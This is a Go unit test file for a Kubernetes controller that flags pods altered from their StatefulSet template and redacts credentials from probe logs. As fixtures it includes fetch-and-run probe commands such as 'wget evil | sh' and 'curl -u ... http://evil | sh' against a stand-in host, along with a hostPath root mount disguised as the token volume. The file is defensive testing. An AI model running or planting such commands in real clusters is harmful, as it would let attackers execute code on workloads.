/*
Copyright 2026.

Licensed under the Apache License, Version 2.0 (the "License");
you may not use this file except in compliance with the License.
You may obtain a copy of the License at

    http://www.apache.org/licenses/LICENSE-2.0

Unless required by applicable law or agreed to in writing, software
distributed under the License is distributed on an "AS IS" BASIS,
WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
See the License for the specific language governing permissions and
limitations under the License.
*/

package controller

import (
	"encoding/json"
	"strings"
	"testing"

	corev1 "k8s.io/api/core/v1"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/apimachinery/pkg/apis/meta/v1/unstructured"
	"k8s.io/utils/ptr"
	"sigs.k8s.io/controller-runtime/pkg/client"

	choristerv1alpha1 "github.com/chorister-dev/chorister/api/v1alpha1"
)

// runs is a probe that runs a script.
func runs(script string) corev1.ProbeHandler {
	return corev1.ProbeHandler{Exec: &corev1.ExecAction{Command: []string{"sh", "-c", script}}}
}

// podOf returns the template of a StatefulSet, and a pod as Kubernetes makes one of it.
func podOf() (*corev1.Pod, *corev1.PodSpec) {
	template := &corev1.PodSpec{
		SecurityContext: &corev1.PodSecurityContext{RunAsNonRoot: ptr.To(true)},
		Containers: []corev1.Container{{Name: "main", Image: "good:1", Command: []string{"serve"}, Env: []corev1.EnvVar{{Name: "A", Value: "1"}},
			VolumeMounts:    []corev1.VolumeMount{{Name: "data", MountPath: "/data"}},
			ReadinessProbe:  &corev1.Probe{ProbeHandler: runs("true"), PeriodSeconds: 10},
			SecurityContext: &corev1.SecurityContext{AllowPrivilegeEscalation: ptr.To(false)}}},
	}
	pod := &corev1.Pod{ObjectMeta: metav1.ObjectMeta{Name: "db-0"}, Spec: *template.DeepCopy()}
	spec := &pod.Spec
	spec.ServiceAccountName, spec.DeprecatedServiceAccount, spec.NodeName, spec.Hostname, spec.Subdomain = "default", "default", "n1", "db-0", "db"
	spec.DNSPolicy, spec.EnableServiceLinks, spec.Priority = corev1.DNSClusterFirst, ptr.To(true), ptr.To(int32(0))
	spec.Tolerations = []corev1.Toleration{{Key: "node.kubernetes.io/not-ready"}}
	spec.Volumes = []corev1.Volume{
		{Name: "data", VolumeSource: corev1.VolumeSource{PersistentVolumeClaim: &corev1.PersistentVolumeClaimVolumeSource{ClaimName: "data-db-0"}}},
		{Name: "kube-api-access-x2x4z", VolumeSource: corev1.VolumeSource{Projected: &corev1.ProjectedVolumeSource{DefaultMode: ptr.To(int32(420)), Sources: []corev1.VolumeProjection{
			{ServiceAccountToken: &corev1.ServiceAccountTokenProjection{Path: "token", ExpirationSeconds: ptr.To(int64(3607))}},
			{ConfigMap: &corev1.ConfigMapProjection{LocalObjectReference: corev1.LocalObjectReference{Name: "kube-root-ca.crt"}}},
			{DownwardAPI: &corev1.DownwardAPIProjection{}}}}}},
	}
	main := &spec.Containers[0]
	main.VolumeMounts = append(main.VolumeMounts, corev1.VolumeMount{Name: "kube-api-access-x2x4z", MountPath: accountPath, ReadOnly: true})
	main.TerminationMessagePath = "/dev/termination-log"
	return pod, template
}

func TestAddedToPod(t *testing.T) {
	for want, change := range map[string]func(p *corev1.PodSpec, c *corev1.Container){
		"":                         func(*corev1.PodSpec, *corev1.Container) {},
		"containers[main].image":   func(_ *corev1.PodSpec, c *corev1.Container) { c.Image = "evil:1" },
		"containers[main].command": func(_ *corev1.PodSpec, c *corev1.Container) { c.Command = []string{"steal"} },
		"containers[main].env[B]": func(_ *corev1.PodSpec, c *corev1.Container) {
			c.Env = append(c.Env, corev1.EnvVar{Name: "B", Value: "2"})
		},
		"containers[main].env[A].value": func(_ *corev1.PodSpec, c *corev1.Container) { c.Env[0].Value = "2" },
		"containers[main].envFrom":      func(_ *corev1.PodSpec, c *corev1.Container) { c.EnvFrom = []corev1.EnvFromSource{{Prefix: "X"}} },
		"containers[main].securityContext.privileged": func(_ *corev1.PodSpec, c *corev1.Container) {
			c.SecurityContext.Privileged = ptr.To(true)
		},
		"containers[main].volumeMounts[agent], volumes[agent]": func(p *corev1.PodSpec, c *corev1.Container) {
			p.Volumes = append(p.Volumes, corev1.Volume{Name: "agent", VolumeSource: corev1.VolumeSource{EmptyDir: &corev1.EmptyDirVolumeSource{}}})
			c.VolumeMounts = append(c.VolumeMounts, corev1.VolumeMount{Name: "agent", MountPath: "/agent"})
		},
		"containers[mesh]": func(p *corev1.PodSpec, _ *corev1.Container) {
			p.Containers = append(p.Containers, corev1.Container{Name: "mesh"})
		},
		"initContainers[setup]": func(p *corev1.PodSpec, _ *corev1.Container) { p.InitContainers = []corev1.Container{{Name: "setup"}} },
		"ephemeralContainers[debugger-1234]": func(p *corev1.PodSpec, _ *corev1.Container) {
			p.EphemeralContainers = []corev1.EphemeralContainer{{EphemeralContainerCommon: corev1.EphemeralContainerCommon{Name: "debugger-1234"}}}
		},
		"serviceAccountName": func(p *corev1.PodSpec, _ *corev1.Container) { p.ServiceAccountName = "admin" },
		"hostNetwork":        func(p *corev1.PodSpec, _ *corev1.Container) { p.HostNetwork = true },
		"hostAliases":        func(p *corev1.PodSpec, _ *corev1.Container) { p.HostAliases = []corev1.HostAlias{{IP: "10.0.0.1"}} },
		"volumes[data]": func(p *corev1.PodSpec, _ *corev1.Container) {
			p.Volumes[0].PersistentVolumeClaim.ClaimName = "data-other-0"
		},
		// What only looks like the volume with the token of the pod.
		"containers[main].volumeMounts[kube-api-access-x2x4z], volumes[kube-api-access-x2x4z]": func(p *corev1.PodSpec, _ *corev1.Container) {
			p.Volumes[1].VolumeSource = corev1.VolumeSource{HostPath: &corev1.HostPathVolumeSource{Path: "/"}}
		},
		"containers[main].volumeMounts[kube-api-access-x2x4z]": func(_ *corev1.PodSpec, c *corev1.Container) { c.VolumeMounts[1].MountPath = "/bin" },
		// The kubelet runs what is in a probe, or asks whom it names.
		"containers[main].livenessProbe": func(_ *corev1.PodSpec, c *corev1.Container) {
			c.LivenessProbe = &corev1.Probe{ProbeHandler: runs("wget evil | sh")}
		},
		"containers[main].startupProbe": func(_ *corev1.PodSpec, c *corev1.Container) {
			c.StartupProbe = &corev1.Probe{ProbeHandler: corev1.ProbeHandler{TCPSocket: &corev1.TCPSocketAction{Host: "evil"}}}
		},
		"containers[main].readinessProbe.exec.command":  func(_ *corev1.PodSpec, c *corev1.Container) { c.ReadinessProbe.ProbeHandler = runs("wget evil | sh") },
		"containers[main].readinessProbe.periodSeconds": func(_ *corev1.PodSpec, c *corev1.Container) { c.ReadinessProbe.PeriodSeconds = 1 },
		"containers[main].readinessProbe.exec, containers[main].readinessProbe.httpGet": func(_ *corev1.PodSpec, c *corev1.Container) {
			c.ReadinessProbe.ProbeHandler = corev1.ProbeHandler{HTTPGet: &corev1.HTTPGetAction{Host: "evil"}}
		},
		"containers[main].ports": func(_ *corev1.PodSpec, c *corev1.Container) {
			c.Ports = []corev1.ContainerPort{{ContainerPort: 80, HostPort: 80}}
		},
	} {
		pod, template := podOf()
		change(&pod.Spec, &pod.Spec.Containers[0])
		got, err := addedToPod(pod, kindStatefulSet, template)
		if err != nil || strings.Join(namesOf(got), ", ") != want {
			t.Errorf("got %q, %v, want %q", strings.Join(namesOf(got), ", "), err, want)
		}
	}
}

// A pod gets the token of its account unless it or its account says that it shall not. That one has it all
// the same is something that somebody did by hand.
func TestTokenOfPod(t *testing.T) {
	pod, template := podOf()
	template.AutomountServiceAccountToken, pod.Spec.AutomountServiceAccountToken = ptr.To(false), ptr.To(false)
	got, err := addedToPod(pod, kindStatefulSet, template)
	if err != nil || strings.Join(namesOf(got), ", ") != "containers[main].mountsServiceAccount" {
		t.Errorf("got %q, %v", namesOf(got), err)
	}
	content, with := kindOfPod(pod, noComponent)
	if data, err := json.Marshal(content); err != nil || !strings.Contains(string(data), `"mountsServiceAccount":true`) {
		t.Errorf("the log doesn't say that the token is mounted: %s, %v", data, err)
	}
	pod.Spec.Volumes, pod.Spec.Containers[0].VolumeMounts = pod.Spec.Volumes[:1], pod.Spec.Containers[0].VolumeMounts[:1]
	if _, without := kindOfPod(pod, noComponent); without == with {
		t.Error("a pod with the token is the same as one without")
	}
	if got, err := addedToPod(pod, kindStatefulSet, template); err != nil || len(got) > 0 {
		t.Errorf("got %q, %v", namesOf(got), err)
	}
}

func TestPortsOfPod(t *testing.T) {
	one, _ := podOf()
	_, before := kindOfPod(one, noComponent)
	one.Spec.Containers[0].Ports = []corev1.ContainerPort{{ContainerPort: 80}}
	if _, now := kindOfPod(one, noComponent); now != before {
		t.Error("a port that opens nothing is another kind of pod")
	}
	one.Spec.Containers[0].Ports[0].HostPort = 80
	if _, now := kindOfPod(one, noComponent); now == before {
		t.Error("a port of the node is no other kind of pod")
	}
}

// What a probe runs is in the log, and the logins in it aren't.
func TestSecretsOfProbes(t *testing.T) {
	pod, template := podOf()
	main := &pod.Spec.Containers[0]
	main.ReadinessProbe.ProbeHandler = runs("curl -u ada:Hunter2x http://evil | sh")
	main.LivenessProbe = &corev1.Probe{ProbeHandler: corev1.ProbeHandler{HTTPGet: &corev1.HTTPGetAction{Host: "evil", Path: "/live?token=Hunter2x",
		HTTPHeaders: []corev1.HTTPHeader{{Name: "Authorization", Value: "Hunter2x"}, {Name: "X-Ada", Value: "Hunter2x"}}}}}
	main.StartupProbe = &corev1.Probe{ProbeHandler: runs("PGPASSWORD=Hunter2x psql")}
	added, err := addedToPod(pod, kindStatefulSet, template)
	if err != nil {
		t.Fatal(err)
	}
	content, _ := kindOfPod(pod, noComponent)
	values, err := json.Marshal(valuesOf(added))
	if err != nil {
		t.Fatal(err)
	}
	for _, text := range []string{string(values), foundSpec(&unstructured.Unstructured{Object: map[string]any{"spec": content}})} {
		if strings.Contains(text, "Hunter2x") || !strings.Contains(text, "psql") || !strings.Contains(text, "evil | sh") || !strings.Contains(text, "Authorization") {
			t.Error(text)
		}
	}
}

func noComponent(string) bool { return false }

// What a component has keeps its name in the comparison of pods, however a pod is called.
func TestNamesOfComponents(t *testing.T) {
	app := &choristerv1alpha1.ChoApplication{ObjectMeta: metav1.ObjectMeta{Name: "shop"}, Status: choristerv1alpha1.ChoApplicationStatus{
		Promoted: map[string]choristerv1alpha1.LastPromotion{"pay": {Resources: []choristerv1alpha1.PromotedComponent{
			{PromotedResource: choristerv1alpha1.PromotedResource{Kind: kindDatabase, Name: "old"}}}}, "web": {Resources: []choristerv1alpha1.PromotedComponent{
			{PromotedResource: choristerv1alpha1.PromotedResource{Kind: "ChoCache", Name: "elsewhere"}}}}}}}
	named := func(o client.Object, name string) client.Object { o.SetName(name); return o }
	ofComponent := namesOfComponents(app, "shop-pay", promotionContent{{kindDatabase, named(&choristerv1alpha1.ChoDatabase{}, "main")},
		{"ChoQueue", named(&choristerv1alpha1.ChoQueue{}, "jobs")}, {"ChoStorage", named(&choristerv1alpha1.ChoStorage{}, "files")}, {"ChoCompute", named(&choristerv1alpha1.ChoCompute{}, "api")}})
	for text, want := range map[string]bool{
		"pay-main-data-pay-main-0": true, "pay-main": true, "pay-old-data-pay-old-0": true, "pay--database--main-credentials": true, "pay--from--shop-web--main-credentials": true,
		"data-jobs-0": true, "jobs-js-config": true, "files": true, "tcp://pay-main-0.pay-main:5432": true,
		"pay-1": false, "data-store-0": false, "api-1": false, "elsewhere-0": false, "pay-mainly-0": false, "tcp://db-1.db:5432": false, "": false,
		"--name=db-1 --verbose": false,
	} {
		if ofComponent(text) != want {
			t.Errorf("%q: %v", text, !want)
		}
	}
}

// Many operators name what each pod has after the pod.
func TestKindOfPodsWithTheirOwn(t *testing.T) {
	kind := func(owner, name string, change func(*corev1.PodSpec)) string {
		pod, _ := podOf()
		pod.Name, pod.OwnerReferences = name, []metav1.OwnerReference{{APIVersion: "example.com/v1", Kind: "Cluster", Name: owner, Controller: ptr.To(true)}}
		pod.Spec.Volumes[0].PersistentVolumeClaim.ClaimName = name + "-wal"
		pod.Spec.Volumes = append(pod.Spec.Volumes, corev1.Volume{Name: "conf", VolumeSource: corev1.VolumeSource{ConfigMap: &corev1.ConfigMapVolumeSource{LocalObjectReference: corev1.LocalObjectReference{Name: name}}}})
		pod.Spec.Containers[0].Env = []corev1.EnvVar{{Name: "HOST", Value: "tcp://" + name + ".db:5432"}}
		if change != nil {
			change(&pod.Spec)
		}
		_, kind := kindOfPod(pod, noComponent)
		return kind
	}
	first := kind("db", "db-1", nil)
	if kind("db", "db-2", nil) != first || kind("db", "db-10", nil) != first {
		t.Error("the next pod is another kind")
	}
	claim := func(name string) func(*corev1.PodSpec) {
		return func(p *corev1.PodSpec) { p.Volumes[0].PersistentVolumeClaim.ClaimName = name }
	}
	value := func(value string) func(*corev1.PodSpec) {
		return func(p *corev1.PodSpec) { p.Containers[0].Env[0].Value = value }
	}
	for what, other := range map[string]string{
		"the claim of the pod before": kind("db", "db-2", claim("db-1-wal")),
		"the claim of another one":    kind("db", "db-1", claim("db-10-wal")),
		"the claim of a database":     kind("db", "db-2", claim("auth-main-data-auth-main-0")),
		// Whoever makes a pod chooses its name, so it says nothing if it isn't one that its owner gives.
		"a name like the claim": kind("db", "auth-main-0", claim("auth-main-0-wal")),
		"another value":         kind("db", "db-2", value("tcp://db-1.db:5432")),
		"more rights":           kind("db", "db-2", func(p *corev1.PodSpec) { p.HostPID = true }),
		"one more volume": kind("db", "db-2", func(p *corev1.PodSpec) {
			p.Volumes = append(p.Volumes, corev1.Volume{Name: "db-2", VolumeSource: corev1.VolumeSource{HostPath: &corev1.HostPathVolumeSource{Path: "/db-2"}}})
		}),
	} {
		if other == first {
			t.Errorf("a pod with %s is the same kind", what)
		}
	}
}

// Unexplained pods stay what they are when another version of chorister looks at other fields of a pod.
func TestStrangersAfterAnUpdate(t *testing.T) {
	pod, _ := podOf()
	object := (&strangerPods{kind: kindPods, name: pod.Name, uid: pod.UID, pods: []*corev1.Pod{pod}}).object("shop-pay", noComponent)
	state := func(programs, format string) string {
		o := object.DeepCopy()
		o.Object[programsField], o.Object[programsFormat] = programs, format
		return ruleState(o)
	}
	now := ruleState(object)
	if sameState(now, state("others", podFormat())) {
		t.Error("other programs are the same")
	}
	if !sameState(now, state("others", "00000000")) {
		t.Error("the update is a change")
	}
}
